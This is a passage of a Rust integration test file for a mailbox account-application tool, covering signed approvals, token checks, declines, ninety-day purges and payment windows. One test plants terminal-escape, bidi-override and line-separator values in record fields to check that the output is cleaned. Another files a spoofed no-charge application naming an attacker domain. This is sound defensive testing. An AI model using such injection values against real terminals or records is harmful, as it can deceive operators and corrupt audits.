    // The lifecycle senders unrecord a failed enqueue, so the line is not left
    // behind to make a later pass read the note as sent.
    assert!(
        !fix.read("accounts/secretary/notices.jsonl")
            .contains("free.anniversary"),
        "a refused enqueue left a notice line: {}",
        fix.read("accounts/secretary/notices.jsonl")
    );
}

/// An application that asked for no charge is never charged, even by the
/// charge-carrying intent: the reviewer's own button and the applicant's answer
/// both have to say pay before a token is drawn.
#[test]
fn an_application_that_asked_for_no_charge_is_never_charged() {
    let fix = Fix::new("safety");
    let record = fix.filed("secretary", "no_charge", &[("rail", "no_charge")]);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let account = fix.account("secretary");
    assert!(account.get("payment").is_none(), "{account}");
    assert!(
        fix.read("ledger/payments.jsonl").is_empty(),
        "nothing owed, no ledger line"
    );
}

/// The three decision verbs write the intent the drain reads, and `show` reads
/// one application back.
#[test]
fn admin_files_a_decision_and_shows_the_application() {
    let fix = Fix::new("ctl");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);

    let out = fix.ctl(&["approve", "secretary", TOKEN]);
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());
    let intent: Value =
        serde_json::from_str(&fix.read(&format!("intents/{}", fix.intents()[0]))).unwrap();
    assert_eq!(intent["kind"], json!("approve"));
    assert_eq!(intent["application"]["username"], json!("secretary"));
    assert_eq!(intent["application"]["status_token"], json!(TOKEN));
    // Every decision intent is signed: the drain refuses one that is not.
    assert_eq!(intent["action"], json!("approve"));
    let sig = intent["sig"].as_str().unwrap();
    assert!(
        sign::verify(b"the approval key", &fix.decision_payload("approve"), sig),
        "{intent}"
    );

    // approve-free files the no-charge kind; decline files a decline.
    for (verb, kind) in [("approve-free", "provision"), ("decline", "decline")] {
        for name in fix.intents() {
            std::fs::remove_file(fix.dir.join("store/intents").join(name)).unwrap();
        }
        let out = fix.ctl(&[verb, "secretary", TOKEN]);
        assert!(out.status.success(), "{}", body(&out));
        let names = fix.intents();
        assert_eq!(names.len(), 1, "{}", body(&out));
        let v: Value = serde_json::from_str(&fix.read(&format!("intents/{}", names[0]))).unwrap();
        assert_eq!(v["kind"], json!(kind), "{verb} should file {kind}");
    }

    let out = fix.ctl(&["show", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    let text = body(&out);
    assert!(text.contains("application secretary"), "{text}");
    assert!(text.contains("cash"), "{text}");

    // A verb the console does not know is refused, and a username the token
    // does not name is refused.
    assert!(!fix.ctl(&["purge", "secretary"]).status.success());
    assert!(!fix.ctl(&["approve", "nobody", TOKEN]).status.success());
    // A decision without a token is refused: the console will not guess which
    // application the operator read.
    assert!(!fix.ctl(&["approve", "secretary"]).status.success());
    // A malformed token is refused, and so is a well-formed one naming no
    // record: neither signs an application, and neither files an intent.
    let out = fix.ctl(&["approve", "secretary", "not-a-token"]);
    assert!(!out.status.success(), "{}", body(&out));
    assert!(body(&out).contains("not a status token"), "{}", body(&out));
    let absent = "zzzzzzzzzzzzzzzzzzzzzzzzzz";
    let out = fix.ctl(&["approve", "secretary", absent]);
    assert!(!out.status.success(), "{}", body(&out));
    assert!(
        body(&out).contains(&format!("no application at token {absent}")),
        "{}",
        body(&out)
    );
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());
    let _ = record;
}

/// The record the console signs is the one the review mail described. The
/// handler owns `applications/<token>.json` and can rewrite it after the mail is
/// sent, so an approval of a record whose covered fields moved is refused, with
/// the field named, and nothing is signed. The same record unchanged approves
/// without any further prompt.
#[test]
fn approve_refuses_a_record_rewritten_after_the_review_mail() {
    let fix = Fix::new("ctl-amended");
    let record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.file_application(&record);
    // The review mail, and the journal line recording what it described.
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.journal().contains("\"review\""),
        "the review line recorded no covered fields: {}",
        fix.journal()
    );

    // The handler turns the paid application into a free one between the mail
    // and the operator's command.
    fix.amend_application(TOKEN, |record| {
        record["no_charge"] = json!(true);
    });
    let out = fix.ctl(&["approve", "secretary", TOKEN]);
    let text = body(&out);
    assert!(!out.status.success(), "{text}");
    assert!(
        text.contains("changed after the review mail") && text.contains("no_charge"),
        "the refusal did not name the field: {text}"
    );
    assert!(
        fix.intents().is_empty(),
        "a rewritten record was signed: {:?}",
        fix.intents()
    );

    // Put it back and the same command signs the record the mail described,
    // printing the fields the signature covers. No extra prompt.
    fix.amend_application(TOKEN, |record| {
        record["no_charge"] = json!(false);
    });
    let out = fix.ctl(&["approve", "secretary", TOKEN]);
    let text = body(&out);
    assert!(out.status.success(), "{text}");
    assert!(
        text.contains("no_charge        false") && text.contains("rail             cash"),
        "the covered fields were not printed: {text}"
    );
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());
}

/// `show` is the audit command, and what it prints is the handler's to write. A
/// stage or rail carrying an escape, a bidi override or a line separator reaches
/// the terminal cleaned; an ordinary record prints exactly as it did.
#[test]
fn show_cleans_handler_written_fields() {
    let fix = Fix::new("show-cleaned");
    fix.filed("secretary", "cash", &[("rail", "cash")]);
    fix.amend_application(TOKEN, |record| {
        record["stage"] = json!("\u{1b}[2Jreceived");
        record["rail"] = json!("ca\u{202e}sh\u{2028}x");
    });
    let out = fix.ctl(&["show", "secretary"]);
    assert!(out.status.success(), "{}", body(&out));
    let text = body(&out);
    assert!(
        !text.chars().any(|c| c.is_control() && c != '\n'),
        "{text:?}"
    );
    assert!(!text.contains('\u{202e}'), "{text:?}");
    assert!(!text.contains('\u{2028}'), "{text:?}");
    assert!(text.contains("stage    ?[2Jreceived"), "{text:?}");
    assert!(text.contains("rail     ca?sh?x"), "{text:?}");

    fix.amend_application(TOKEN, |record| {
        record["stage"] = json!("received");
        record["rail"] = json!("cash");
    });
    let out = fix.ctl(&["show", "secretary"]);
    let text = body(&out);
    assert!(text.contains("stage    received"), "{text:?}");
    assert!(text.contains("rail     cash"), "{text:?}");
}

/// A decision signs the application its token names, not whichever application
/// was filed last for the username. Anyone can file a second application between
/// the review mail and the terminal, and signing that one would approve facts
/// nobody reviewed: its no-charge answer, its domain and its mail keys.
#[test]
fn a_decision_signs_the_application_its_token_names() {
    let fix = Fix::new("ctl-token");
    let first = fix.filed("secretary", "cash", &[("rail", "cash")]);
    // A second application for the same name, filed later, asking for no charge
    // and naming an own domain: approving it would be a free account on the
    // attacker's keys.
    let mut second = first.clone();
    second["status_token"] = json!(OTHER_TOKEN);
    second["filed_at"] = json!(kyriakon_control_core::util::filed_at());
    second["rail"] = json!("no_charge");
    second["no_charge"] = json!(true);
    second["domain"] = json!("attacker.example");
    std::fs::write(
        fix.dir
            .join(format!("store/applications/{OTHER_TOKEN}.json")),
        serde_json::to_vec_pretty(&second).unwrap(),
    )
    .unwrap();

    // The command names the first application, and the intent carries its token
    // even though the second is newer.
    let out = fix.ctl(&["approve", "secretary", TOKEN]);
    assert!(out.status.success(), "{}", body(&out));
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());
    let intent: Value =
        serde_json::from_str(&fix.read(&format!("intents/{}", fix.intents()[0]))).unwrap();
    assert_eq!(intent["application"]["status_token"], json!(TOKEN));
    assert_eq!(intent["action"], json!("approve"));
    let sig = intent["sig"].as_str().unwrap();
    assert!(
        sign::verify(b"the approval key", &fix.decision_payload("approve"), sig),
        "{intent}"
    );
    // The second application is untouched: no decision was recorded on it.
    let untouched: Value =
        serde_json::from_str(&fix.read(&format!("applications/{OTHER_TOKEN}.json"))).unwrap();
    assert!(untouched.get("decided_at").is_none(), "{untouched}");

    // A token that names a different username is refused, and files nothing.
    let out = fix.ctl(&["approve", "alice", OTHER_TOKEN]);
    assert!(!out.status.success(), "{}", body(&out));
    assert!(
        body(&out).contains("is for secretary, not alice"),
        "{}",
        body(&out)
    );
    assert_eq!(fix.intents().len(), 1, "{:?}", fix.intents());
}

/// A decline is not purged inside either window: the status link answers for a
/// week, and the record is application data held for ADR 0005's ninety days.
/// The drain waits for both before it clears the record and releases the name.
#[test]
fn a_decline_waits_for_ninety_days_and_for_its_week_long_link() {
    let fix = Fix::new("decline");
    // The applicant gave an address outside the platform, so the decline is
    // mailed. Without one nothing is sent, which the next test covers.
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("decline", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    // The first run decides; the record is fresh and the link live, so nothing
    // is purged.
    assert!(
        fix.dir
            .join(format!("store/applications/{TOKEN}.json"))
            .exists(),
        "a fresh decline is held inside its ninety days"
    );
    assert!(fix.sent().contains("was declined"), "{}", fix.sent());
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "nothing is released before the windows: {}",
        fix.scripts_log()
    );
    assert!(
        !fix.dir.join("store/holds/secretary.json").exists(),
        "a decline over no approval holds no name"
    );

    // Past ninety days from filing but inside the link's week, which a decision
    // taken late leaves open after the ninety days end: the page keeps
    // answering, the answers are cleared on time, and the name is not released.
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let kept: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert!(
        kept["answers"].as_object().is_some_and(|a| a.is_empty()),
        "the answers survived the ninety days while the link was live: {kept}"
    );
    assert!(
        kept.get("outside_address").is_none(),
        "the applicant's address survived the ninety days: {kept}"
    );
    assert!(
        kept["stage"].as_str().unwrap().starts_with("declined"),
        "the page's stage went with the answers: {kept}"
    );
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "the name was released while the link still answered: {}",
        fix.scripts_log()
    );

    // Both windows past: the record is cleared and the username released.
    let mut app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    app["decided_at"] = json!(kyriakon_control_core::util::after_days(-8));
    fix.rewrite_record(&app);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join(format!("store/applications/{TOKEN}.json"))
            .exists(),
        "both windows past, the application is cleared away"
    );
    assert!(
        fix.scripts_log().contains("delete-user.sh secretary"),
        "the username is released: {}",
        fix.scripts_log()
    );
    let _ = record;
}

/// The record boundary is the ninetieth day: a declined application filed
/// ninety days ago is still held, and the next day's pass clears it.
#[test]
fn a_declined_record_survives_ninety_days_and_purges_on_the_ninety_first() {
    let fix = Fix::new("decline-boundary");
    let mut record = fix.filed("secretary", "cash", &[("rail", "cash")]);
    record["stage"] = json!("declined: no reason given");
    record["decided_at"] = json!(kyriakon_control_core::util::after_days(-8));
    record["filed_at"] = json!(kyriakon_control_core::util::after_days(-90));
    fix.rewrite_record(&record);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let path = fix.dir.join(format!("store/applications/{TOKEN}.json"));
    assert!(path.exists(), "the ninetieth day is inside the window");
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "the name was released on the boundary: {}",
        fix.scripts_log()
    );

    record["filed_at"] = json!(kyriakon_control_core::util::after_days(-91));
    fix.rewrite_record(&record);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!path.exists(), "the record survived the ninety-first day");
    assert!(
        fix.scripts_log().contains("delete-user.sh secretary"),
        "the username is released: {}",
        fix.scripts_log()
    );
}

/// A body's declined record keeps its domain through the ninety-day sweep, so
/// the purge reads it as a body and not a half-made personal account. The
/// applicant's own name is left alone even when the box already holds it.
#[test]
fn a_declined_body_keeps_its_domain_and_leaves_the_applicants_name_alone() {
    let fix = Fix::new("decline-body-purge");
    let record = fix.filed_body("warden");
    fix.file_application(&record);
    assert!(fix.drain().status.success());

    // The group approval journals `applying` and then fails at provisioning, so
    // the purge's half-made test has a line to find under this token.
    fix.provision_fails();
    fix.decide("approve", "warden");
    assert!(fix.drain().status.success());
    let journal = fix.journal();
    assert!(
        journal.contains(&format!("\"status_token\":\"{TOKEN}\""))
            && journal.contains("\"outcome\":\"applying\""),
        "the approval left no half-made line: {journal}"
    );

    // The decline records the decision, and the record still names its domain.
    fix.decide("decline", "warden");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let declined: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert!(
        declined["stage"].as_str().unwrap().starts_with("declined"),
        "{declined}"
    );
    assert_eq!(declined["domain"], json!("parish.example"), "{declined}");

    // The applicant's name is on the box and in the keyring, with no account
    // record, which is the shape a person purge would erase.
    fix.set_passwd("warden:x:1000:1000::/home/warden:/sbin/nologin\n");
    std::fs::create_dir_all(fix.dir.join("keyring")).unwrap();
    std::fs::write(fix.dir.join("keyring/warden.asc"), "published key").unwrap();

    // Past ninety days while the link still answers: the answers go and the
    // domain stays.
    fix.amend_application(TOKEN, |record| {
        record["filed_at"] = json!(kyriakon_control_core::util::after_days(-100));
    });
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let kept: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert_eq!(
        kept["domain"],
        json!("parish.example"),
        "the domain went with the answers, so the purge reads a body as a person: {kept}"
    );
    assert!(
        kept["answers"].as_object().is_some_and(|a| a.is_empty()),
        "the answers survived the ninety days: {kept}"
    );

    // Both windows past: the record goes, and the applicant's box account and
    // keyring entry are untouched.
    fix.amend_application(TOKEN, |record| {
        record["decided_at"] = json!(kyriakon_control_core::util::after_days(-8));
    });
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join(format!("store/applications/{TOKEN}.json"))
            .exists(),
        "the declined body's record was not purged"
    );
    assert!(
        fix.passwd_file().contains("warden:"),
        "the purge released a body applicant's name as a half-made person: {}",
        fix.passwd_file()
    );
    assert!(
        fix.dir.join("keyring/warden.asc").exists(),
        "the purge removed a body applicant's published key"
    );
    assert!(
        !fix.dir.join("store/holds/warden.json").exists(),
        "the purge held a body applicant's name for ninety days"
    );
    let log = fix.scripts_log();
    assert!(
        !log.contains("delete-user.sh warden"),
        "the purge deleted a body applicant's box account: {log}"
    );
    assert!(
        !log.contains("publish-mail-key.sh --remove warden"),
        "the purge removed a body applicant's key: {log}"
    );
    assert!(fix.journal().contains("purged"), "{}", fix.journal());
}

/// An approval that fails after `add-user.sh` leaves a live OS account, its
/// Maildir, the keyring file and the virtuals line with no `account.json`: the
/// record is written last. A decline must erase what the approval made rather
/// than mark the application declined over an account no sweep starts from, and
/// hold the name for ninety days because the address existed long enough to
/// receive mail.
#[test]
fn a_decline_after_a_failed_approval_erases_the_half_made_account() {
    let fix = Fix::new("decline-half-made");
    // The builder refuses, so the approval stops after add-user.sh and before
    // the account record.
    fix.provision_fails();
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    // The half-made account: on the box, with a keyring entry and a stored key,
    // and no record.
    assert!(
        fix.passwd_file().contains("secretary:"),
        "{}",
        fix.passwd_file()
    );
    assert!(fix.dir.join("keyring/secretary.asc").exists());
    assert!(fix.dir.join("store/keys/secretary.pub").exists());
    assert!(!fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());

    // The decline erases it instead of deciding over it.
    fix.decide("decline", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.passwd_file().contains("secretary:"),
        "the half-made account stayed: {}",
        fix.passwd_file()
    );
    assert!(
        fix.scripts_log().contains("delete-user.sh secretary"),
        "the account was never erased: {}",
        fix.scripts_log()
    );
    assert!(
        !fix.dir.join("keyring/secretary.asc").exists(),
        "the keyring entry stayed"
    );
    assert!(
        fix.scripts_log()
            .contains("publish-mail-key.sh --remove secretary"),
        "the published key stayed: {}",
        fix.scripts_log()
    );
    assert!(
        !fix.dir.join("store/keys/secretary.pub").exists(),
        "the stored key stayed"
    );
    assert!(!fix
        .dir
        .join("store/accounts/secretary/account.json")
        .exists());
    // The name is held, with the date a later approval refuses on.
    let hold: Value = serde_json::from_str(&fix.read("holds/secretary.json")).unwrap();
    let until = OffsetDateTime::parse(
        hold["until"].as_str().unwrap(),
        &time::format_description::well_known::Rfc3339,
    )
    .unwrap();
    assert!(until > OffsetDateTime::now_utc(), "{hold}");
    // The application is still on file, decided.
    let app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert!(
        app["stage"].as_str().unwrap().starts_with("declined"),
        "{app}"
    );

    // Past the ninety days and the link's week, the purge clears the
    // application and leaves the name held and the box empty.
    let mut app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    app["decided_at"] = json!("2026-09-01T00:00:00Z");
    fix.rewrite_record(&app);
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir
            .join(format!("store/applications/{TOKEN}.json"))
            .exists(),
        "the windows past, the application is cleared away"
    );
    assert!(
        !fix.passwd_file().contains("secretary:"),
        "{}",
        fix.passwd_file()
    );
    assert!(
        fix.dir.join("store/holds/secretary.json").exists(),
        "the name's hold was lost"
    );
    assert!(
        fix.journal().contains("half-made account was erased first"),
        "the journal does not say why the name is held: {}",
        fix.journal()
    );
    assert!(fix.journal().contains("purged"), "{}", fix.journal());
    let _ = record;
}

/// The approval publishes no key when it stops at the keyring write, so the
/// decline's erase asks the keys repository for a removal that is already done
/// and does not fail, deletes no account and holds no name: nothing reached the
/// box.
#[test]
fn a_decline_after_an_approval_that_made_nothing_removes_no_key_and_holds_nothing() {
    let fix = Fix::new("decline-half-made-absent");
    let mut record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    // No mail key, so the approval is refused at the keyring write: after its
    // "applying" line and before add-user.sh.
    record["mail_keys"] = json!([]);
    fix.rewrite_record(&record);
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    assert!(fix.drain().status.success());
    assert!(!fix.dir.join("keyring/secretary.asc").exists());
    assert!(!fix.dir.join("store/keys/secretary.pub").exists());

    fix.decide("decline", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let app: Value =
        serde_json::from_str(&fix.read(&format!("applications/{TOKEN}.json"))).unwrap();
    assert!(
        app["stage"].as_str().unwrap().starts_with("declined"),
        "{app}"
    );
    assert!(
        fix.scripts_log()
            .contains("publish-mail-key.sh --remove secretary"),
        "the unused name was never offered a removal: {}",
        fix.scripts_log()
    );
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "{}",
        fix.scripts_log()
    );
    assert!(
        !fix.dir.join("store/holds/secretary.json").exists(),
        "a name the box never held was held for ninety days"
    );
}

/// A decline over a box account the application's approval never began is still
/// refused: the name is in use by somebody else, and a purge must not delete
/// what holds it. The half-made case needs the journal's `applying` line.
#[test]
fn a_decline_of_a_name_the_approval_never_began_keeps_the_box_account() {
    let fix = Fix::new("decline-adopted-box");
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    // The operator made this one by hand; no approval of this application ran.
    std::fs::write(
        fix.path("passwd"),
        "secretary:x:1000:1000::/home/secretary:/sbin/nologin\n",
    )
    .unwrap();
    fix.decide("decline", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    assert!(
        fix.passwd_file().contains("secretary:"),
        "a decline deleted an account it did not make: {}",
        fix.passwd_file()
    );
    assert!(
        !fix.scripts_log().contains("delete-user.sh"),
        "{}",
        fix.scripts_log()
    );
    assert!(
        !fix.dir.join("store/holds/secretary.json").exists(),
        "a name nothing proved was held for ninety days"
    );
    let _ = record;
}

/// Move a stored record's `filed_at` into the past, as the calendar does
/// between passes.
fn age_filed_at(fix: &Fix, rel: &str, days: i64) {
    let path = fix.dir.join("store").join(rel);
    let mut record: Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
    let old = OffsetDateTime::now_utc() - time::Duration::days(days);
    record["filed_at"] = json!(old
        .format(&time::format_description::well_known::Rfc3339)
        .unwrap());
    std::fs::write(&path, serde_json::to_vec_pretty(&record).unwrap()).unwrap();
}

/// ADR 0005's ninety days: an approved application's answers are cleared from
/// the mailbox's copy and the token record on the first pass after the window,
/// while `account.json` keeps the payment and the outside address. The token is
/// journalled once, and a second pass adds no line.
#[test]
fn an_approved_applications_answers_purge_after_ninety_days() {
    let fix = Fix::new("purge-approved");
    let record = fix.filed_with(
        "secretary",
        "cash",
        &[("rail", "cash"), ("cannot_pay", "I have no money")],
        Some("applicant@example.invalid"),
        Some((UPLOAD_KEY, "works")),
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let copy = "accounts/secretary/application.json";
    let token = format!("applications/{TOKEN}.json");
    assert!(
        fix.dir.join("store").join(copy).exists(),
        "the approval copies the application into the account"
    );
    age_filed_at(&fix, copy, 100);
    age_filed_at(&fix, &token, 100);
    close_payment_window(&fix, copy);
    close_payment_window(&fix, &token);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        !fix.dir.join("store").join(copy).exists(),
        "the mailbox's copy still holds the answers"
    );
    assert!(
        !fix.dir.join("store").join(&token).exists(),
        "the token record still holds the answers"
    );
    assert!(
        !fix.dir
            .join("store")
            .join(format!("reviewed/{TOKEN}.json"))
            .exists(),
        "the root review snapshot outlived the application"
    );
    let account = fix.account("secretary");
    assert_eq!(
        account["outside_address"],
        json!("applicant@example.invalid"),
        "{account}"
    );
    assert!(
        account["payment"].is_object(),
        "the payment block stays with the account: {account}"
    );

    let line = format!("\"intent\":\"purge-{TOKEN}\"");
    let counted = || fix.journal().matches(&line).count();
    assert_eq!(counted(), 2, "applying and purged, once: {}", fix.journal());
    assert!(
        fix.journal().contains("\"kind\":\"purge\""),
        "{}",
        fix.journal()
    );

    // A retry over the cleared store adds nothing.
    assert!(fix.drain().status.success());
    assert_eq!(counted(), 2, "{}", fix.journal());
}

/// #901: an approval on the ninety-day boundary opens a fourteen-day payment
/// window, and the purge must leave the record until that window closes: a
/// payment through the link after the purge pass still credits the account.
#[test]
fn an_application_approved_on_the_purge_boundary_survives_its_open_window() {
    let fix = Fix::new("purge-open-window");
    let record = fix.filed(
        "secretary",
        "card",
        &[("rail", "card"), ("cannot_pay", "I have no money")],
    );
    fix.file_application(&record);
    assert!(fix.drain().status.success());

    // The review ran late: the application is past ninety days when it is
    // approved, and the approval opens a fresh window.
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);
    fix.decide("approve", "secretary");
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    let token_ref = fix.account("secretary")["payment"]["token_ref"]
        .as_str()
        .expect("a paid approval draws a token")
        .to_string();

    let copy = "accounts/secretary/application.json";
    let application = format!("applications/{TOKEN}.json");
    assert!(
        fix.dir.join("store").join(copy).exists(),
        "the approval copies the answers"
    );
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.dir.join("store").join(copy).exists(),
        "the purge removed the copy while the payment window is open"
    );
    assert!(
        fix.dir.join("store").join(&application).exists(),
        "the purge removed the record a payment can still name"
    );
    assert!(
        !fix.journal()
            .contains(&format!("\"intent\":\"purge-{TOKEN}\"")),
        "{}",
        fix.journal()
    );

    // The join survives and the application text does not, in both copies.
    let kept: Value = serde_json::from_str(&fix.read(&application)).unwrap();
    assert_eq!(
        kept["payment"]["token_ref"],
        json!(token_ref),
        "the payment join did not survive: {kept}"
    );
    assert!(
        kept["answers"].as_object().is_some_and(|a| a.is_empty()),
        "the answers were kept: {kept}"
    );
    assert!(
        kept["mail_keys"].as_array().is_some_and(|k| k.is_empty()),
        "the keys were kept: {kept}"
    );
    assert!(
        kept.get("outside_address").is_none(),
        "the applicant's address was kept: {kept}"
    );
    let copy_text = fix.read(copy);
    assert!(
        copy_text.contains(&token_ref),
        "the mailbox copy lost the join: {copy_text}"
    );
    assert!(
        !copy_text.contains("cannot_pay") && !copy_text.contains("I have no money"),
        "the mailbox copy kept the answers: {copy_text}"
    );
    let snapshot_text = fix.read(&format!("reviewed/{TOKEN}.json"));
    assert!(
        snapshot_text.contains(&token_ref),
        "the root snapshot lost the join: {snapshot_text}"
    );
    assert!(
        !snapshot_text.contains("cannot_pay") && !snapshot_text.contains("I have no money"),
        "the root snapshot kept the answers: {snapshot_text}"
    );

    // The card payment the mailed link opens still resolves through that
    // record and credits the account.
    fix.stripe_session_repair(TOKEN);
    fix.webhook("evt_purge_paid", "invoice.paid", invoice("in_purge_paid"));
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.account("secretary")["payment"]["paid_until"].is_string(),
        "the payment after the purge pass did not credit the account"
    );
    assert_eq!(payment_lines(&fix).len(), 1, "{:?}", payment_lines(&fix));
}

/// A shortfall credit rewrites the mailbox's payment block while the window
/// stays open. That write merges only the block, so the shared record keeps its
/// decision stage and its stripped answers.
#[test]
fn a_shortfall_credit_does_not_restore_the_purged_answers() {
    let fix = Fix::new("purge-shortfall");
    let token = approved_paid(&fix, "secretary", "cash");
    let copy = "accounts/secretary/application.json";
    let application = format!("applications/{TOKEN}.json");
    age_filed_at(&fix, copy, 100);
    age_filed_at(&fix, &application, 100);
    assert!(fix.drain().status.success());
    let stripped: Value = serde_json::from_str(&fix.read(&application)).unwrap();
    assert!(
        stripped["answers"]
            .as_object()
            .is_some_and(|answers| answers.is_empty()),
        "the answers were not stripped: {stripped}"
    );

    let out = fix.ctl(&[
        "credit",
        "--token",
        &token,
        "--rail",
        "cash",
        "--amount",
        "1.00",
        "--received",
        "2026-10-04",
    ]);
    assert!(out.status.success(), "{}", body(&out));
    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));

    let kept: Value = serde_json::from_str(&fix.read(&application)).unwrap();
    assert_eq!(
        kept["stage"],
        json!("approved: an account was made"),
        "the credit put the mailbox copy's stale stage back: {kept}"
    );
    assert!(
        kept["answers"]
            .as_object()
            .is_some_and(|answers| answers.is_empty()),
        "the credit restored the purged answers: {kept}"
    );
    assert_eq!(
        kept["payment"]["window"]["state"],
        json!("open"),
        "the shortfall closed the window: {kept}"
    );
}

/// Inside the window the answers stay: the boundary is the ninetieth day, and
/// nothing is purged before it ends.
#[test]
fn an_approved_applications_answers_are_kept_inside_ninety_days() {
    let fix = Fix::new("purge-inside");
    approved_paid(&fix, "secretary", "cash");
    let copy = "accounts/secretary/application.json";
    let token = format!("applications/{TOKEN}.json");
    age_filed_at(&fix, copy, 10);
    age_filed_at(&fix, &token, 10);

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(
        fix.dir.join("store").join(copy).exists(),
        "the answers were purged inside the window"
    );
    assert!(
        fix.dir.join("store").join(&token).exists(),
        "the token record was purged inside the window"
    );
    assert!(
        !fix.journal()
            .contains(&format!("\"intent\":\"purge-{TOKEN}\"")),
        "{}",
        fix.journal()
    );
}

/// An application draft nobody returned to goes on the seven days the capsule's
/// spec sets, counted from its last answer. One saved inside the window stays,
/// so an applicant still walking the flow is not swept mid-way.
#[test]
fn an_abandoned_draft_is_purged_after_seven_days_and_a_younger_one_survives() {
    let fix = Fix::new("draft-purge");
    fix.write_draft(TOKEN, &[("username", "secretary"), ("whose", "person")]);
    fix.write_draft(
        OTHER_TOKEN,
        &[("username", "treasurer"), ("whose", "person")],
    );
    // The abandoned one: last answered eight days ago.
    let path = fix.dir.join(format!("store/drafts/{TOKEN}.json"));
    let mut draft: Value =
        serde_json::from_str(&fix.read(&format!("drafts/{TOKEN}.json"))).unwrap();
    draft["updated_at"] = json!(kyriakon_control_core::util::after_days(-8));
    std::fs::write(&path, serde_json::to_vec_pretty(&draft).unwrap()).unwrap();

    let out = fix.drain();
    assert!(out.status.success(), "{}", body(&out));
    assert!(!path.exists(), "the abandoned draft survived the sweep");
    let journal = fix.journal();
    assert!(
        journal.contains(&format!("purge-draft-{TOKEN}")) && journal.contains("\"purged\""),
        "the draft purge was not journalled: {journal}"
    );
    assert!(
        fix.dir
            .join(format!("store/drafts/{OTHER_TOKEN}.json"))
            .exists(),
        "a draft saved inside the seven days was swept"
    );
}

/// An application that was never decided is abandoned after the window: its
/// record goes and its username is released when nothing holds it. A record
/// whose filing date cannot be read is left alone, because the boundary cannot
/// be proved.
#[test]
fn an_abandoned_application_purges_after_ninety_days_and_releases_the_username() {
    let fix = Fix::new("purge-abandoned");
    let record = fix.filed_with("secretary", "cash", &[("rail", "cash")], None, None);
    let path = fix.dir.join(format!("store/applications/{TOKEN}.json"));
    std::fs::write(&path, serde_json::to_vec_pretty(&record).unwrap()).unwrap();
    age_filed_at(&fix, &format!("applications/{TOKEN}.json"), 100);

    let mut undated = record.clone();
    undated["status_token"] = json!(OTHER_TOKEN);
    undated["filed_at"] = json!("last Tuesday");
    let undated_path = fix
        .dir
        .join(format!("store/applications/{OTHER_TOKEN}.json"));
    std::fs::write(&undated_path, serde_json::to_vec_pretty(&undated).unwrap()).unwrap();

